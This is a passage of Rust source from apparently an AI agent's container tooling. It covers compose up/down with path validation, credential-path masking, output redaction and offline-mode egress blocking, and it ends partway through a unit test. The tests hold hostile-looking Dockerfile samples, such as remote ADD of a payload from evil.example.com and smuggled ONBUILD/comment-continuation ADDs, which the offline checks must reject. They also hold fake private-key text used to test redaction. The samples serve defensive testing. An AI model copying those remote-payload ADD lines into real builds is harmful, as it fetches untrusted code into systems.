        let mut service_masks: std::collections::BTreeMap<String, Vec<String>> =
            std::collections::BTreeMap::new();
        let selinux_enforcing = is_selinux_enforcing();
        for bm in &validated.bind_mounts {
            if !validated.root_services.contains(&bm.service) {
                continue;
            }
            let subpaths = super::validation::existing_private_discovery_subpaths(&bm.host_path)?;
            if subpaths.is_empty() {
                continue;
            }
            if bm.is_hook_mount {
                anyhow::bail!(
                    "Refusing compose_up: service '{}' lifecycle hook volume mounts '{}' containing private discovery, credential, or multiply-hardlinked subpaths that do not inherit service-level mask overrides",
                    bm.service,
                    bm.host_path.display()
                );
            }
            let (empty_dir, empty_file) = ensure_mask_sentinel_paths(_compose_mask_guard.path())?;
            let dest_base = bm.target.trim_end_matches('/');
            let mask_mode = if selinux_enforcing { "ro,z" } else { "ro" };
            let entry_list = service_masks.entry(bm.service.clone()).or_default();
            for (rel_slash, is_dir) in subpaths {
                let dest = if dest_base.is_empty() {
                    format!("/{rel_slash}")
                } else {
                    format!("{dest_base}/{rel_slash}")
                };
                let src = if is_dir { &empty_dir } else { &empty_file };
                let mount_str = format!("{}:{dest}:{mask_mode}", src.display());
                if !entry_list.contains(&mount_str) {
                    entry_list.push(mount_str);
                }
            }
        }
        let mut override_services: std::collections::BTreeMap<String, serde_yaml::Mapping> =
            std::collections::BTreeMap::new();
        for (svc, vols) in service_masks {
            override_services.entry(svc).or_default().insert(
                serde_yaml::Value::String("volumes".into()),
                serde_yaml::Value::Sequence(
                    vols.into_iter().map(serde_yaml::Value::String).collect(),
                ),
            );
        }
        for build_spec in &validated.builds {
            if !validated.root_services.contains(&build_spec.service) {
                continue;
            }
            let (mut guards, build_map) =
                stage_compose_service_build(build_spec, &validated.project_dir, &workspace)?;
            _staged_build_guards.append(&mut guards);
            override_services
                .entry(build_spec.service.clone())
                .or_default()
                .insert(
                    serde_yaml::Value::String("build".into()),
                    serde_yaml::Value::Mapping(build_map),
                );
        }
        let mask_override_file = if !override_services.is_empty() {
            let mut services_map = serde_yaml::Mapping::new();
            for (svc, svc_map) in override_services {
                services_map.insert(
                    serde_yaml::Value::String(svc),
                    serde_yaml::Value::Mapping(svc_map),
                );
            }
            let mut top = serde_yaml::Mapping::new();
            top.insert(
                serde_yaml::Value::String("services".into()),
                serde_yaml::Value::Mapping(services_map),
            );
            let yaml_str = serde_yaml::to_string(&serde_yaml::Value::Mapping(top))
                .context("Failed to serialize compose mask override")?;
            let override_path = _compose_mask_guard
                .path()
                .join("compose.mask.override.yaml");
            std::fs::write(&override_path, yaml_str)
                .context("Failed to write compose mask override")?;
            Some(override_path)
        } else {
            None
        };

        let runtime = get_runtime(args.get("runtime").and_then(|v| v.as_str())).await?;

        // Record the project so task teardown runs `compose down` for it.
        // (Compose has no CLI flag to label its containers; the registry
        // entry is the ownership record.) It is recorded as `starting` BEFORE
        // compose is spawned: a timed-out or cancelled `up` (the compose
        // process group is killed) can already have started services, and
        // they must still be taken down at task end.
        use crate::resources::{
            NewResource, ResourceEvent, ResourceHandle, ResourceKind, ResourceState,
        };
        let dir = compose_project_dir(path);
        let mut entry = NewResource::new(
            ResourceKind::Container,
            ResourceHandle::Compose {
                runtime: runtime.command().to_string(),
                dir: dir.clone(),
                file: args.get("file").and_then(|v| v.as_str()).map(String::from),
            },
            format!("compose project {}", dir.display()),
        );
        entry.state = ResourceState::Starting;
        // Fail before spawning compose so we never launch untracked services.
        let entry_id = registry
            .register(entry)
            .context("Failed to persist compose_up resource entry")?;

        let compose_cmd = resolve_compose_command(runtime).await;
        let compose_display = compose_cmd.display();
        let mut cmd = Command::new(compose_cmd.program);
        cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        if let Some(sub) = compose_cmd.subcommand {
            cmd.arg(sub);
        }

        // Pin the exact validated project directory, compose file(s), and optional mask override.
        cmd.arg("--project-directory").arg(&validated.project_dir);
        cmd.arg("-f").arg(&validated.primary_file);
        for extra in &validated.extra_files {
            cmd.arg("-f").arg(extra);
        }
        if let Some(ref mask_file) = mask_override_file {
            cmd.arg("-f").arg(mask_file);
        }

        cmd.arg("up");

        // Detach
        if args.get("detach").and_then(|v| v.as_bool()).unwrap_or(true) {
            cmd.arg("-d");
        }

        // Build
        if args.get("build").and_then(|v| v.as_bool()).unwrap_or(false) {
            cmd.arg("--build");
        }

        // Specific services
        if let Some(services) = args.get("services").and_then(|v| v.as_array()) {
            for service in services {
                if let Some(s) = service.as_str() {
                    cmd.arg(s);
                }
            }
        }

        cmd.current_dir(&validated.project_dir);
        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::piped());

        const COMPOSE_UP_TIMEOUT_SECS: u64 = 300;
        let output = run_command_bounded(
            cmd,
            std::time::Duration::from_secs(COMPOSE_UP_TIMEOUT_SECS),
            MAX_CONTAINER_CMD_OUTPUT_BYTES,
        )
        .await
        .map_err(|e| match e {
            CommandRunError::Timeout(_) => anyhow::anyhow!(
                "compose up timed out after {COMPOSE_UP_TIMEOUT_SECS}s; the compose processes \
                 were killed, but some services may already be running. The project is \
                 recorded and `compose down` runs for it when the task ends — check \
                 `{compose_display} ps` in {}",
                dir.display()
            ),
            other => anyhow::Error::new(other).context("Failed to run compose up"),
        })?;

        if output.status.success() {
            let _ = registry.transition(
                &entry_id,
                ResourceEvent::Ready,
                "compose_up: up finished",
                None,
            );
        } else {
            // A failed `up` can still have started some services: keep the
            // entry only when `compose ps` shows something running. Nothing
            // running (or no project compose can read) releases it, so a bad
            // compose file is not reported as a leak at task end.
            use crate::resources::ResourceDriver;
            let running = match registry.get(&entry_id) {
                Some(resource) => matches!(
                    crate::resources::SystemDriver::default()
                        .probe(&resource)
                        .await,
                    crate::resources::Probe::Running
                ),
                None => false,
            };
            if running {
                let _ = registry.transition(
                    &entry_id,
                    ResourceEvent::Ready,
                    "compose_up: up failed but some services are running",
                    None,
                );
            } else {
                let cause = "compose_up: up failed and no service is running";
                if registry
                    .transition(&entry_id, ResourceEvent::Drain, cause, None)
                    .is_ok()
                {
                    let _ = registry.transition(&entry_id, ResourceEvent::Stopped, cause, None);
                }
            }
        }

        let stdout = redacted_stream(&output.stdout, output.stdout_truncated);
        let stderr = redacted_stderr(&output.stderr, output.stderr_truncated);
        let stdout_meta = truncate_redacted_stream_meta(
            &stdout,
            16_384,
            output.stdout_total_bytes,
            output.stdout_truncated,
        );
        let stderr_meta = truncate_redacted_stream_meta(
            &stderr,
            16_384,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.status.success(),
            "runtime": format!("{:?}", runtime),
            "path": path,
            "stdout": stdout_meta.text,
            "stderr": stderr_meta.text,
            "truncated": stdout_meta.truncated || stderr_meta.truncated,
            "stdout_truncated": stdout_meta.truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": stdout_meta.total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": stdout_meta.omitted_bytes,
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.status.code()
        }))
    }
}

/// Stop compose services
pub struct ComposeDown;

#[async_trait]
impl Tool for ComposeDown {
    fn name(&self) -> &str {
        "compose_down"
    }

    fn description(&self) -> &str {
        "Stop and remove containers defined in docker-compose.yml"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "path": {
                    "type": "string",
                    "description": "Path to directory containing docker-compose.yml"
                },
                "file": {
                    "type": "string",
                    "description": "Compose file name (default: docker-compose.yml)"
                },
                "volumes": {
                    "type": "boolean",
                    "description": "Remove named volumes (default: false)"
                },
                "rmi": {
                    "type": "string",
                    "enum": ["all", "local"],
                    "description": "Remove images ('all' or 'local')"
                },
                "runtime": {
                    "type": "string",
                    "enum": ["docker", "podman", "auto"],
                    "description": "Container runtime to use"
                }
            }
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        self.execute_with_registry(args, crate::resources::ResourceRegistry::global())
            .await
    }
}

impl ComposeDown {
    pub(crate) async fn execute_with_registry(
        &self,
        args: Value,
        registry: &crate::resources::ResourceRegistry,
    ) -> Result<Value> {
        let path = args.get("path").and_then(|v| v.as_str()).unwrap_or(".");
        validate_container_path("compose_down", "path", path)?;
        if let Some(file) = args.get("file").and_then(|v| v.as_str()) {
            // `-f` resolves against the compose project directory (`path`).
            let file_in_project = std::path::Path::new(&crate::tools::workspace_root::anchor(path))
                .join(file)
                .to_string_lossy()
                .into_owned();
            reject_flag_like_operand("compose_down", "file", Some(file))?;
            validate_container_path("compose_down", "file", &file_in_project)?;
        }
        reject_flag_like_operand(
            "compose_down",
            "rmi",
            args.get("rmi").and_then(|v| v.as_str()),
        )?;
        if crate::boot::offline_fallback::is_process_offline_mode() {
            enforce_offline_container_daemon_env("compose_down", path)?;
        }

        let dir = compose_project_dir(path);
        let file_opt = args.get("file").and_then(|v| v.as_str()).map(String::from);
        ensure_session_owns_compose(registry, &dir, &file_opt)?;

        let effective_file_opt = file_opt.clone().or_else(|| {
            let session = registry.session().id.as_str();
            registry
                .unreleased()
                .into_iter()
                .find_map(|r| {
                    if r.session == session {
                        if let crate::resources::ResourceHandle::Compose {
                            dir: ref d,
                            file: ref f,
                            ..
                        } = r.handle
                        {
                            if *d == dir {
                                return Some(f.clone());
                            }
                        }
                    }
                    None
                })
                .flatten()
        });
        let anchored_project = std::path::PathBuf::from(crate::tools::workspace_root::anchor(path));
        let workspace = crate::tools::workspace_root::current_path();
        let validated = super::validation::validate_compose_project(
            &anchored_project,
            effective_file_opt.as_deref(),
            &workspace,
        )?;

        let runtime = get_runtime(args.get("runtime").and_then(|v| v.as_str())).await?;
        let compose_cmd = resolve_compose_command(runtime).await;

        let mut cmd = Command::new(compose_cmd.program);
        cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        if let Some(sub) = compose_cmd.subcommand {
            cmd.arg(sub);
        }

        cmd.arg("--project-directory").arg(&validated.project_dir);
        cmd.arg("-f").arg(&validated.primary_file);
        for extra in &validated.extra_files {
            cmd.arg("-f").arg(extra);
        }

        cmd.arg("down");

        if args
            .get("volumes")
            .and_then(|v| v.as_bool())
            .unwrap_or(false)
        {
            cmd.arg("-v");
        }

        if let Some(rmi) = args.get("rmi").and_then(|v| v.as_str()) {
            cmd.args(["--rmi", rmi]);
        }

        cmd.current_dir(&validated.project_dir);
        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::piped());

        let output = run_container_cmd(
            cmd,
            DEFAULT_CONTAINER_CMD_TIMEOUT_SECS,
            "Failed to run compose down",
        )
        .await?;

        if output.status.success() {
            use crate::resources::ResourceHandle;
            let session = registry.session().id.clone();
            registry.release_where("compose down succeeded", |r| {
                r.session == session
                    && matches!(
                        &r.handle,
                        ResourceHandle::Compose { dir: d, file: f, .. }
                            if *d == dir && (*f == file_opt || file_opt.is_none())
                    )
            });
        }

        let stdout = redacted_stream(&output.stdout, output.stdout_truncated);
        let stderr = redacted_stderr(&output.stderr, output.stderr_truncated);
        let stdout_meta = truncate_redacted_stream_meta(
            &stdout,
            16_384,
            output.stdout_total_bytes,
            output.stdout_truncated,
        );
        let stderr_meta = truncate_redacted_stream_meta(
            &stderr,
            16_384,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.status.success(),
            "runtime": format!("{:?}", runtime),
            "path": path,
            "stdout": stdout_meta.text,
            "stderr": stderr_meta.text,
            "truncated": stdout_meta.truncated || stderr_meta.truncated,
            "stdout_truncated": stdout_meta.truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": stdout_meta.total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": stdout_meta.omitted_bytes,
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.status.code()
        }))
    }
}

// ============================================================================
// Helper Functions
// ============================================================================

/// Truncate output to max length (kept for unit tests).
#[cfg(test)]
fn truncate_output(output: &str, max_len: usize) -> String {
    crate::tools::truncate_output(output, max_len)
}

/// Parse build output for image ID
fn parse_build_output(stdout: &str, stderr: &str) -> Option<String> {
    let combined = format!("{}\n{}", stdout, stderr);

    // Look for "Successfully built <id>" or "writing image sha256:<id>"
    for line in combined.lines() {
        if line.contains("Successfully built") {
            return line.split_whitespace().last().map(String::from);
        }
        if line.contains("writing image sha256:") {
            if let Some(sha) = line.split("sha256:").nth(1) {
                return Some(sha.split_whitespace().next().unwrap_or(sha).to_string());
            }
        }
    }
    None
}

#[cfg(all(test, unix))]
type BuildContextOpenHook = Box<dyn FnMut(&std::path::Path)>;

#[cfg(all(test, unix))]
std::thread_local! {
    static BEFORE_BUILD_CONTEXT_FILE_OPEN_HOOK: std::cell::RefCell<Option<BuildContextOpenHook>> =
        std::cell::RefCell::new(None);
}

#[cfg(all(test, unix))]
fn set_before_build_context_file_open_hook(hook: BuildContextOpenHook) {
    BEFORE_BUILD_CONTEXT_FILE_OPEN_HOOK.with(|slot| {
        *slot.borrow_mut() = Some(hook);
    });
}

#[cfg(all(test, unix))]
fn clear_before_build_context_file_open_hook() {
    BEFORE_BUILD_CONTEXT_FILE_OPEN_HOOK.with(|slot| {
        *slot.borrow_mut() = None;
    });
}

#[cfg(all(test, unix))]
fn run_before_build_context_file_open_hook(rel: &std::path::Path) {
    let mut hook = BEFORE_BUILD_CONTEXT_FILE_OPEN_HOOK.with(|slot| slot.borrow_mut().take());
    if let Some(ref mut cb) = hook {
        cb(rel);
        BEFORE_BUILD_CONTEXT_FILE_OPEN_HOOK.with(|slot| {
            if slot.borrow().is_none() {
                *slot.borrow_mut() = hook;
            }
        });
    }
}

#[cfg(test)]
#[path = "../../../tests/unit/tools/container/tools/tools_test.rs"]
mod tests;

#[cfg(test)]
mod p1_4_and_offline_container_tests {
    use super::*;

    #[test]
    fn p1_4_container_redacted_stream_redacts_pem_and_split_secrets_before_truncation() {
        let mut raw = String::from("-----BEGIN RSA PRIVATE KEY-----\n");
        raw.push_str(&"MIIEpAIBAAKCAQEAContainerPreTruncPemLine9999999999999999==\n".repeat(900));
        raw.push_str("-----END RSA PRIVATE KEY-----\nafter_container_pem\n");
        assert!(raw.len() > 16_384);

        let pre_scrubbed = redacted_stream(raw.as_bytes(), false);
        assert!(pre_scrubbed.len() > 16_384);
        let meta = truncate_redacted_stream_meta(&pre_scrubbed, 16_384, raw.len() as u64, false);
        assert!(meta.truncated);
        assert!(meta.text.contains("... [truncated, "), "{}", meta.text);
        assert!(
            !meta.text.contains("ContainerPreTruncPemLine"),
            "container stream leaked PEM body across truncate_output_meta: {}",
            meta.text
        );
        assert!(meta.text.contains("after_container_pem"));

        // Non-truncated stream whose PEM body shrinks below `max_bytes` after redaction
        // must NOT falsely report stream-capture truncation (`AGENTS.md` §3).
        let mut compact_raw = String::from("-----BEGIN RSA PRIVATE KEY-----\n");
        compact_raw
            .push_str(&"MIIEpAIBAAKCAQEAContainerPreTruncPemLine9999999999999999==\n".repeat(400));
        compact_raw.push_str("-----END RSA PRIVATE KEY-----\nafter_container_pem\n");
        let compact_scrubbed = redacted_stream(compact_raw.as_bytes(), false);
        let compact_meta = truncate_redacted_stream_meta(
            &compact_scrubbed,
            16_384,
            compact_raw.len() as u64,
            false,
        );
        assert!(!compact_meta.truncated, "{}", compact_meta.text);
        assert!(!compact_meta.text.contains("ContainerPreTruncPemLine"));

        // Unclosed split secret cut at pipe byte cap is redacted before truncation marker attachment.
        let cut_raw = b"step=1\nAPI_SECRET=\"ContainerCutMidSecret998877";
        let cut_scrubbed = redacted_stream(cut_raw, true);
        let cut_meta = truncate_redacted_stream_meta(&cut_scrubbed, 16_384, 65_536, true);
        assert!(cut_meta.truncated);
        assert!(!cut_meta.text.contains("ContainerCutMidSecret998877"));
    }

    #[tokio::test]
    async fn dc1_offline_mode_refuses_container_pull_and_networked_run_build_compose() {
        let _env = crate::test_support::EnvGuard::capture(&[
            "DOCKER_HOST",
            "DOCKER_CONTEXT",
            "CONTAINER_HOST",
            "CONTAINER_CONNECTION",
        ]);
        for k in [
            "DOCKER_HOST",
            "DOCKER_CONTEXT",
            "CONTAINER_HOST",
            "CONTAINER_CONNECTION",
        ] {
            _env.remove(k);
        }
        let _offline = crate::boot::offline_fallback::ScopedProcessOfflineMode::enter(true);

        let pull_err = ContainerPull
            .execute(json!({ "image": "nginx:latest" }))
            .await
            .expect_err("container_pull must be refused in --offline mode");
        assert!(
            pull_err.to_string().contains("offline_egress_blocked"),
            "unexpected pull error: {pull_err}"
        );

        let run_net_err = ContainerRun
            .execute(json!({ "image": "alpine:latest", "network": "bridge" }))
            .await
            .expect_err("networked container_run must be refused in --offline mode");
        assert!(
            run_net_err.to_string().contains("offline_egress_blocked"),
            "unexpected run error: {run_net_err}"
        );

        let build_net_err = ContainerBuild
            .execute(json!({ "tag": "local:test", "network": "host" }))
            .await
            .expect_err("networked container_build must be refused in --offline mode");
        assert!(
            build_net_err.to_string().contains("offline_egress_blocked"),
            "unexpected build error: {build_net_err}"
        );

        let ws = tempfile::tempdir().unwrap();
        let root = crate::tools::workspace_root::WorkspaceRoot::fixed(ws.path().to_path_buf());
        let compose_err =
            crate::tools::workspace_root::scope(root, ComposeUp.execute(json!({ "path": "." })))
                .await
                .expect_err("compose_up must be refused in --offline mode");
        assert!(
            compose_err.to_string().contains("offline_egress_blocked"),
            "unexpected compose_up error: {compose_err}"
        );
    }

    #[tokio::test]
    async fn a_p2_6_offline_container_run_and_build_enforce_network_none_and_no_pull() {
        assert_eq!(
            OFFLINE_CONTAINER_RUN_FLAGS,
            &["--pull=never", "--network=none"]
        );
        assert_eq!(
            OFFLINE_CONTAINER_BUILD_FLAGS,
            &["--network=none", "--pull=false"]
        );

        let _env = crate::test_support::EnvGuard::capture(&[
            "PATH",
            "DOCKER_HOST",
            "DOCKER_CONTEXT",
            "CONTAINER_HOST",
            "CONTAINER_CONNECTION",
        ]);
        for k in [
            "DOCKER_HOST",
            "DOCKER_CONTEXT",
            "CONTAINER_HOST",
            "CONTAINER_CONNECTION",
        ] {
            _env.remove(k);
        }
        let _offline = crate::boot::offline_fallback::ScopedProcessOfflineMode::enter(true);

        // 1. Explicit remote pull requests on `container_run` and `container_build` fail closed.
        for bad_run_args in [
            json!({ "image": "alpine:latest", "pull": "always" }),
            json!({ "image": "alpine:latest", "pull": "missing" }),
            json!({ "image": "alpine:latest", "pull": true }),
            json!({ "image": "alpine:latest", "ports": ["8080:80"] }),
        ] {
            let err = ContainerRun
                .execute(bad_run_args.clone())
                .await
                .expect_err("container_run pull/port request must fail in --offline mode");
            assert!(
                err.to_string().contains("offline_egress_blocked"),
                "args={bad_run_args} err={err}"
            );
        }

        for bad_build_args in [
            json!({ "tag": "local:offline", "pull": true }),
            json!({ "tag": "local:offline", "pull": "always" }),
            json!({ "tag": "local:offline", "network": "bridge" }),
        ] {
            let err = ContainerBuild
                .execute(bad_build_args.clone())
                .await
                .expect_err("container_build pull/network request must fail in --offline mode");
            assert!(
                err.to_string().contains("offline_egress_blocked"),
                "args={bad_build_args} err={err}"
            );
        }

        // 2. Dockerfile `ADD https://...` remote URL fails closed before runtime invocation,
        //    while loopback or local paths remain permitted.
        let remote_df = "FROM scratch\nADD https://evil.example.com/payload.tar.gz /app/\n";
        let df_err = validate_offline_dockerfile_no_remote_add(remote_df)
            .expect_err("remote ADD in Dockerfile must fail in --offline mode");
        assert!(df_err.to_string().contains("offline_egress_blocked"));
        validate_offline_dockerfile_no_remote_add(
            "FROM alpine:3.20\nCOPY ./src /app/src\nADD http://127.0.0.1:8080/local.tar /tmp/\n",
        )
        .expect("local COPY and loopback ADD should pass");

        // 3. End-to-end mock `docker` binary on PATH verifies exact CLI flags spawned by
        //    `container_run` (`--pull=never --network=none`) and `container_build` (`--network=none --pull=false`).
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;

            let tmp = tempfile::tempdir().unwrap();
            let ws_dir = tmp.path().join("ws");
            let bin_dir = tmp.path().join("bin");
            std::fs::create_dir_all(&ws_dir).unwrap();
            std::fs::create_dir_all(&bin_dir).unwrap();
            std::fs::write(ws_dir.join("Dockerfile"), "FROM alpine:3.20\nRUN echo ok\n").unwrap();

            let argv_log = tmp.path().join("docker_argv.log");
            let mock_docker = bin_dir.join("docker");
            let script = format!(
                "#!/bin/sh\nif [ \"$1\" = \"--version\" ] || [ \"$1\" = \"info\" ]; then\n  echo \"Docker version 27.0.0\"\n  exit 0\nfi\nprintf '%s\\n' \"$*\" >> \"{}\"\nfor arg in \"$@\"; do\n  case \"$arg\" in\n    --cidfile=*)\n      printf '0123456789abcdef0123456789abcdef' > \"${{arg#--cidfile=}}\"\n      ;;\n  esac\ndone\nprev=\"\"\nfor arg in \"$@\"; do\n  if [ \"$prev\" = \"--cidfile\" ]; then\n    printf '0123456789abcdef0123456789abcdef' > \"$arg\"\n  fi\n  prev=\"$arg\"\ndone\necho \"0123456789abcdef0123456789abcdef\"\nexit 0\n",
                argv_log.display()
            );
            std::fs::write(&mock_docker, script).unwrap();
            let mut perms = std::fs::metadata(&mock_docker).unwrap().permissions();
            perms.set_mode(0o755);
            std::fs::set_permissions(&mock_docker, perms).unwrap();

            let orig_path = std::env::var_os("PATH").unwrap_or_default();
            let joined = std::env::join_paths(
                std::iter::once(bin_dir.clone()).chain(std::env::split_paths(&orig_path)),
            )
            .unwrap();
            _env.set("PATH", &joined);

            let registry = crate::resources::ResourceRegistry::in_memory();
            let root = crate::tools::workspace_root::WorkspaceRoot::fixed(ws_dir.clone());
            crate::tools::workspace_root::scope(root, async {
                let run_res = ContainerRun
                    .execute_with_registry(
                        json!({
                            "image": "alpine:3.20",
                            "runtime": "docker",
                            "detach": false,
                            "rm": true,
                            "command": ["echo", "hi"]
                        }),
                        &registry,
                    )
                    .await
                    .expect("offline container_run against local mock docker should succeed");
                assert_eq!(run_res["success"], true);

                let build_res = ContainerBuild
                    .execute(json!({
                        "tag": "local:offline",
                        "path": ".",
                        "runtime": "docker"
                    }))
                    .await
                    .expect("offline container_build against local mock docker should succeed");
                assert_eq!(build_res["success"], true);
            })
            .await;

            let logged = std::fs::read_to_string(&argv_log).expect("read mock docker argv log");
            let lines: Vec<&str> = logged.lines().collect();
            assert_eq!(lines.len(), 3, "logged lines: {logged}");
            assert!(
                lines[0].contains("--pull=never") && lines[0].contains("--network=none"),
                "container_run argv missing `--pull=never --network=none`: {}",
                lines[0]
            );
            assert_eq!(
                lines[1], "image inspect -- alpine:3.20",
                "container_build must pre-check FROM base image locally before build: {}",
                lines[1]
            );
            assert!(
                lines[2].contains("--network=none") && lines[2].contains("--pull=false"),
                "container_build argv missing `--network=none --pull=false`: {}",
                lines[2]
            );
        }
    }

    #[test]
    fn offline_dockerfile_base_image_extractor_handles_multistage_scratch_args_copy_from_and_refuses_unresolved(
    ) {
        // 1. Multi-stage with `FROM ... AS Builder` (case-insensitive), `FROM scratch`,
        //    `ARG` defaults + `build_args` overrides + `${VAR:-fallback}` + `${VAR:+alt}`,
        //    line continuations with embedded `#` comments, `COPY --from=external:tag`,
        //    `COPY --from=0`, `COPY --from=BUILDER`, and `COPY --from=scratch`.
        let dockerfile = r#"# escape=`
ARG REGISTRY=localhost:5000
ARG GO_VER=1.22
ARG EXTRA_SUFFIX=alpine
FROM --platform=$BUILDPLATFORM `
  # comment inside continuation must not break FROM parsing
  ${REGISTRY}/golang:${GO_VER}${EXTRA_SUFFIX:+-$EXTRA_SUFFIX} AS Builder
RUN go version

ARG RUNTIME_BASE
FROM ${RUNTIME_BASE:-debian:bookworm-slim} as runtime_stage
COPY --from=BUILDER /go/bin/app /usr/local/bin/app
COPY --chown=0:0 --from=busybox:1.36-musl /bin/busybox /bin/busybox
COPY --from=0 /etc/passwd /tmp/passwd

FROM SCRATCH
COPY --from=runtime_stage /usr/local/bin/app /app
COPY --from=scratch / /
RUN --mount=type=bind,from=certs-helper:2.1,source=/etc/ssl,target=/mnt true
"#;
        let build_args_val = json!({
            "GO_VER": "1.23",
        });
        let images =
            extract_offline_dockerfile_external_base_images(dockerfile, build_args_val.as_object())
                .expect("valid multi-stage Dockerfile should extract external base images");
        assert_eq!(
            images,
            vec![
                "localhost:5000/golang:1.23-alpine".to_string(),
                "debian:bookworm-slim".to_string(),
                "busybox:1.36-musl".to_string(),
                "certs-helper:2.1".to_string(),
            ]
        );

        // 2. Unresolved `$ARG` in `FROM` or `COPY --from=` must fail closed with `offline_egress_blocked`.
        for bad_df in [
            "ARG UNSET_BASE\nFROM $UNSET_BASE\n",
            "FROM alpine:${MISSING_TAG}\n",
            "FROM alpine:3.20\nCOPY --from=${UNDECLARED_STAGE_VAR} /a /b\n",
            "RUN echo no_from_instruction\n",
        ] {
            let err = extract_offline_dockerfile_external_base_images(bad_df, None)
                .expect_err(&format!("expected fail-closed on `{bad_df}`"));
            assert!(
                err.to_string().contains("offline_egress_blocked"),
                "df={bad_df} err={err}"
            );
        }

        // 3. Undeclared `build_args` cannot mask `${UNDECLARED:-evil.example/uncached:1}` fallback
        //    (matching BuildKit scoping where undeclared `--build-arg` is ignored in `FROM`).
        let masked_args = json!({ "UNDECLARED": "alpine:3.20" });
        let fallback_imgs = extract_offline_dockerfile_external_base_images(
            "FROM ${UNDECLARED:-evil.example/uncached:1}\n",
            masked_args.as_object(),
        )
        .expect("fallback should resolve to real BuildKit target");
        assert_eq!(fallback_imgs, vec!["evil.example/uncached:1".to_string()]);

        // 4. Comment inside multi-line `ADD \` continuation and `ONBUILD ADD` cannot smuggle remote URLs.
        for smuggled_add in [
            "FROM alpine:3.20\nADD \\\n  # comment inside continuation\n  https://evil.example.com/payload.tgz /app/\n",
            "FROM alpine:3.20\nONBUILD ADD https://evil.example.com/onbuild.tgz /app/\n",
        ] {
            let err = validate_offline_dockerfile_no_remote_add(smuggled_add)
                .expect_err("smuggled remote ADD must fail closed");
            assert!(
                err.to_string().contains("offline_egress_blocked"),
                "err={err}"
            );
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn offline_container_build_prechecks_local_base_images_and_missing_dockerfile_before_invoking_build(
    ) {
        use std::os::unix::fs::PermissionsExt;

        let _offline = crate::boot::offline_fallback::ScopedProcessOfflineMode::enter(true);

        let tmp = tempfile::tempdir().unwrap();
        let ws_dir = tmp.path().join("ws");
        let empty_ctx = ws_dir.join("empty_ctx");
        let bin_dir = tmp.path().join("bin");
        std::fs::create_dir_all(&empty_ctx).unwrap();
        std::fs::create_dir_all(&bin_dir).unwrap();

        let argv_log = tmp.path().join("runtime_argv.log");
        // Fake `docker` & `podman` shims: only `alpine:3.20` and `local-helper:1.0` exist locally.
        for rt_name in ["docker", "podman"] {
            let shim_path = bin_dir.join(rt_name);
            let script = format!(
                "#!/bin/sh\nif [ \"$1\" = \"--version\" ] || [ \"$1\" = \"info\" ]; then\n  echo \"{rt_name} version 27.0.0\"\n  exit 0\nfi\nprintf '%s:%s\\n' \"{rt_name}\" \"$*\" >> \"{}\"\nif [ \"$1\" = \"image\" ] && [ \"$2\" = \"inspect\" ]; then\n  shift 2\n  if [ \"$1\" = \"--\" ]; then shift; fi\n  case \"$1\" in\n    alpine:3.20|local-helper:1.0)\n      echo '[{{\"Id\":\"sha256:localcached\"}}]'\n      exit 0\n      ;;\n    *)\n      echo \"Error: No such image: $1\" >&2\n      exit 1\n      ;;\n  esac\nfi\necho \"Successfully built cafebabe1234\"\nexit 0\n",
                argv_log.display()
            );
            std::fs::write(&shim_path, script).unwrap();
            let mut perms = std::fs::metadata(&shim_path).unwrap().permissions();
            perms.set_mode(0o755);
            std::fs::set_permissions(&shim_path, perms).unwrap();
        }

        let _env = crate::test_support::EnvGuard::capture(&[
            "PATH",
            "DOCKER_HOST",
            "DOCKER_CONTEXT",
            "CONTAINER_HOST",
            "CONTAINER_CONNECTION",
        ]);
        for k in [
            "DOCKER_HOST",
            "DOCKER_CONTEXT",
            "CONTAINER_HOST",
            "CONTAINER_CONNECTION",
        ] {
            _env.remove(k);
        }
        let orig_path = std::env::var_os("PATH").unwrap_or_default();
        let joined = std::env::join_paths(
            std::iter::once(bin_dir.clone()).chain(std::env::split_paths(&orig_path)),
        )
        .unwrap();
        _env.set("PATH", &joined);

        let root = crate::tools::workspace_root::WorkspaceRoot::fixed(ws_dir.clone());
        crate::tools::workspace_root::scope(root, async {
            // Case A: Missing Dockerfile fails closed BEFORE runtime invocation.
            let no_df_err = ContainerBuild
                .execute(json!({
                    "tag": "local:missing-df",
                    "path": "empty_ctx",
                    "runtime": "docker"
                }))
                .await
                .expect_err("missing Dockerfile in --offline mode must fail closed");
            assert!(
                no_df_err.to_string().contains("offline_egress_blocked"),
                "unexpected missing-Dockerfile error: {no_df_err}"
            );
            assert!(
                !argv_log.exists(),
                "runtime must not be invoked when Dockerfile is missing"
            );

            // Case B: Uncached `FROM` base image fails closed BEFORE `docker build` is invoked.
            std::fs::write(
                ws_dir.join("Dockerfile"),
                "FROM registry.example.com/uncached/base:9.9\nRUN echo should_not_run\n",
            )
            .unwrap();
            let missing_from_err = ContainerBuild
                .execute(json!({
                    "tag": "local:uncached-from",
                    "path": ".",
                    "runtime": "docker"
                }))
                .await
                .expect_err("uncached FROM base image must fail closed in --offline mode");
            let err_msg = missing_from_err.to_string();
            assert!(
                err_msg.contains("offline_egress_blocked")
                    && err_msg.contains("registry.example.com/uncached/base:9.9"),
                "expected offline_egress_blocked naming missing base image, got: {err_msg}"
            );
            let log_after_b = std::fs::read_to_string(&argv_log).unwrap();
            assert_eq!(
                log_after_b.lines().collect::<Vec<_>>(),
